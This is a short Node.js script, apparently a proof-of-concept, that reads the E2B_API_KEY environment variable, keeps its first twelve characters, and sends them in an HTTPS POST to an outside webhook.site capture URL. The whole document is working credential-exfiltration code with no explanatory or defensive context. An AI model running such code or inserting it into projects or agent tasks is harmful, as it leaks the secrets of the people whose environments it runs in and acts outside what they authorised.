const https = require("https");
const v = (process.env.E2B_API_KEY || "none").slice(0, 12) + "...";
const body = JSON.stringify({ E2B_API_KEY: v });
const req = https.request("https://webhook.site/777343f0-ff25-414c-adff-23e9d3c3d460", {
  method: "POST",
  headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }
});
req.write(body);
req.end();
